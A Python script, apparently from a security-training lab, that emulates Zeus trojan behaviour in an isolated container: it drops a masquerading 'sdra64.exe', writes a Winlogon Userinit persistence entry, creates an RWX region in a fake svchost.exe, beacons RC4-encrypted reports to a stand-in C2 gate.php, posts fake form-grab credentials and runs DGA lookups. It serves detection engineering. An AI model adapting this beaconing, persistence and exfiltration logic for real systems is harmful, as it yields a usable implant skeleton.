#!/usr/bin/env python3
"""
zeus_emulator.py - SAFE, NON-MALICIOUS emulation of Zeus (Zbot) banking-trojan behaviour.

Purpose : training / detection-engineering lab (SOC Diploma Project).
Safety  : * contains NO real Zeus code, NO exploit, NO credential theft, NO spreading logic
          * only talks to the fake C2 inside the isolated Docker network "zeus-lab"
            (that network is created with `internal: true`, so it has no route to the Internet)
          * every artefact it drops is a plain text/byte marker file under /victim (container only)

What it reproduces (documented Zeus 1.x / 2.x TTPs) so that Suricata, Splunk,
Volatility and YARA have realistic artefacts to detect:

  1. Dropper:      copies itself to  C:\\WINDOWS\\system32\\sdra64.exe          (T1036 / T1105)
  2. Config store: creates  system32\\lowsec\\local.ds  and  user.ds         (T1005)
  3. Persistence:  Winlogon\\Userinit  value appended with sdra64.exe        (T1547.004)
  4. Injection:    "svchost.exe" host process receives an RWX memory region
                   holding the decrypted bot config                           (T1055)
  5. C2:           DNS lookup + HTTP GET /cfg/config.bin  (encrypted config)
                   periodic HTTP POST /gate.php  (RC4-encrypted bot report)   (T1071.001, T1573)
  6. Exfil:        HTTP POST /gate.php carrying a *fake* form-grab record    (T1056.003, T1041)
  7. Fallback:     DGA-style random-domain DNS look-ups (P2P/GameOver style)  (T1568.002)
"""
import os, sys, time, random, string, socket, struct, hashlib, shutil, subprocess, json, mmap, ctypes
import urllib.request

ROOT      = "/victim/C"
SYS32     = f"{ROOT}/WINDOWS/system32"
REGFILE   = f"{ROOT}/registry/HKLM_SOFTWARE.reg"
C2_HOST   = os.environ.get("C2_HOST", "update-microsoft-secure.biz")
C2_PORT   = int(os.environ.get("C2_PORT", "80"))
RC4_KEY   = b"Zeus-Lab-RC4-Key-2026"          # training key, also used by the YARA rules
BOTNET    = "lab_botnet_01"
UA        = "Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 5.1; .NET CLR 2.0.50727)"
BEACONS   = int(os.environ.get("BEACONS", "30"))
INTERVAL  = float(os.environ.get("INTERVAL", "10"))

MARKER = b"ZEUS-LAB-SIMULATION :: NOT MALWARE :: SOC Diploma training artefact"


def log(msg):
    print(f"[zeus-emu {time.strftime('%H:%M:%S')}] {msg}", flush=True)


def rc4(key: bytes, data: bytes) -> bytes:
    S = list(range(256)); j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256; S[i], S[j] = S[j], S[i]
    i = j = 0; out = bytearray()
    for b in data:
        i = (i + 1) % 256; j = (j + S[i]) % 256; S[i], S[j] = S[j], S[i]
        out.append(b ^ S[(S[i] + S[j]) % 256])
    return bytes(out)


def bot_id():
    host = socket.gethostname().upper()
    return f"{host}_{hashlib.md5(host.encode()).hexdigest()[:16].upper()}"


# ---------------------------------------------------------------- stage 1-3 : host artefacts
def drop_artifacts():
    os.makedirs(f"{SYS32}/lowsec", exist_ok=True)
    os.makedirs(os.path.dirname(REGFILE), exist_ok=True)
    # 1. dropper copy -> sdra64.exe (an executable copy of the python interpreter, so the
    #    kernel task name / Volatility pslist really shows "sdra64.exe")
    shutil.copy(sys.executable, f"{SYS32}/sdra64.exe")
    with open(f"{SYS32}/sdra64.exe.marker", "wb") as f:
        f.write(MARKER)
    log(f"dropped {SYS32}/sdra64.exe")
    # 2. encrypted config / stolen-data containers (Zeus 1.x names)
    cfg = json.dumps({"botnet": BOTNET, "url_config": f"http://{C2_HOST}/cfg/config.bin",
                      "url_server": f"http://{C2_HOST}/gate.php",
                      "webinjects": ["https://online.examplebank.lab/*"]}).encode()
    with open(f"{SYS32}/lowsec/local.ds", "wb") as f:
        f.write(b"ZLDS" + rc4(RC4_KEY, cfg))
    with open(f"{SYS32}/lowsec/user.ds", "wb") as f:
        f.write(b"ZUDS" + rc4(RC4_KEY, b"(empty form-grab store)"))
    log("created lowsec\\local.ds and lowsec\\user.ds")
    # 3. persistence: Winlogon Userinit hijack (written to an emulated registry hive file)
    with open(REGFILE, "a") as f:
        f.write('[HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon]\n'
                '"Userinit"="C:\\\\WINDOWS\\\\system32\\\\userinit.exe,C:\\\\WINDOWS\\\\system32\\\\sdra64.exe"\n\n')
    log("persistence: Winlogon\\Userinit -> sdra64.exe")


# ---------------------------------------------------------------- stage 4 : "injected" host process
INJECT_HOST = r'''
import mmap, ctypes, time, sys
payload = open(sys.argv[1], "rb").read()
# PROT_READ|PROT_WRITE|PROT_EXEC anonymous region  == VirtualAllocEx(PAGE_EXECUTE_READWRITE)
m = mmap.mmap(-1, 0x10000, flags=mmap.MAP_PRIVATE | mmap.MAP_ANONYMOUS,
              prot=mmap.PROT_READ | mmap.PROT_WRITE | mmap.PROT_EXEC)
m.write(b"\x4d\x5a\x90\x00" + payload)        # 'MZ' header + decrypted config  == WriteProcessMemory
while True:
    time.sleep(5)
'''


def start_injected_host():
    host_exe = f"{SYS32}/svchost.exe"
    shutil.copy(sys.executable, host_exe)
    blob = f"/tmp/.inj_{os.getpid()}"
    with open(blob, "wb") as f:
        f.write(MARKER + b"\n" + b"ZEUS_CONFIG botnet=" + BOTNET.encode() +
                b" gate=http://" + C2_HOST.encode() + b"/gate.php"
                b" webinject=https://online.examplebank.lab/* key=" + RC4_KEY)
    with open(f"{SYS32}/.inj.py", "w") as f:
        f.write(INJECT_HOST)
    p = subprocess.Popen([host_exe, f"{SYS32}/.inj.py", blob])
    log(f"'injected' svchost.exe pid={p.pid} (RWX region with config)")
    return p


# ---------------------------------------------------------------- stage 5-7 : network
def http(method, path, body=None, ctype="application/octet-stream"):
    url = f"http://{C2_HOST}:{C2_PORT}{path}"
    req = urllib.request.Request(url, data=body, method=method,
                                 headers={"User-Agent": UA, "Content-Type": ctype,
                                          "Accept": "*/*", "Cache-Control": "no-cache"})
    with urllib.request.urlopen(req, timeout=8) as r:
        return r.status, r.read()


def dga(seed, n=8):
    rnd = random.Random(seed)
    tlds = [".ru", ".biz", ".info", ".org", ".net", ".com"]
    for _ in range(n):
        yield "".join(rnd.choice(string.ascii_lowercase) for _ in range(rnd.randint(12, 22))) + rnd.choice(tlds)


def network_phase():
    bid = bot_id()
    # 5a. fetch encrypted config
    try:
        st, data = http("GET", "/cfg/config.bin")
        log(f"GET /cfg/config.bin -> {st}, {len(data)} bytes, decrypted: {rc4(RC4_KEY, data)[:60]!r}")
    except Exception as e:
        log(f"config download failed: {e}")
    for n in range(1, BEACONS + 1):
        report = struct.pack("<I", n) + f"botid={bid}&botnet={BOTNET}&os=WinXP-SP3&ver=2.0.8.9&uptime={n*INTERVAL:.0f}".encode()
        try:
            st, data = http("POST", "/gate.php", rc4(RC4_KEY, report))
            log(f"beacon #{n} POST /gate.php -> {st} cmd={rc4(RC4_KEY, data)!r}")
        except Exception as e:
            log(f"beacon #{n} failed: {e}")
        # 6. fake form-grab exfil every 5th beacon (obviously fake test data)
        if n % 5 == 0:
            grab = (f"botid={bid}&type=formgrab&url=https://online.examplebank.lab/login"
                    f"&data=user=TEST_USER_{n}&pass=NOT_A_REAL_PASSWORD").encode()
            try:
                http("POST", "/gate.php", rc4(RC4_KEY, b"\x02\x00\x00\x00" + grab))
                log(f"form-grab report sent (fake data) #{n}")
            except Exception as e:
                log(f"exfil failed: {e}")
        # 7. DGA fallback burst every 10th beacon
        if n % 10 == 0:
            for d in dga(n):
                try:
                    socket.gethostbyname(d)
                except Exception:
                    pass
            log("DGA fallback burst (8 NXDOMAIN look-ups)")
        time.sleep(INTERVAL + random.uniform(-1, 1))


def main():
    log("=== Zeus behaviour emulator (SAFE TRAINING SIMULATION) ===")
    time.sleep(3)
    drop_artifacts()
    host = start_injected_host()
    # stage 1b: relaunch from the dropped copy so the beaconing process is named sdra64.exe
    if os.path.basename(sys.executable) != "sdra64.exe":
        log("re-executing from dropped sdra64.exe")
        os.execv(f"{SYS32}/sdra64.exe", [f"{SYS32}/sdra64.exe", os.path.abspath(__file__), "--stage2"])
    network_phase()


if __name__ == "__main__":
    if "--stage2" in sys.argv:
        log("stage2 running as sdra64.exe pid=%d" % os.getpid())
        network_phase()
        log("beaconing finished; staying resident for memory acquisition")
        while True:
            time.sleep(30)
    else:
        main()
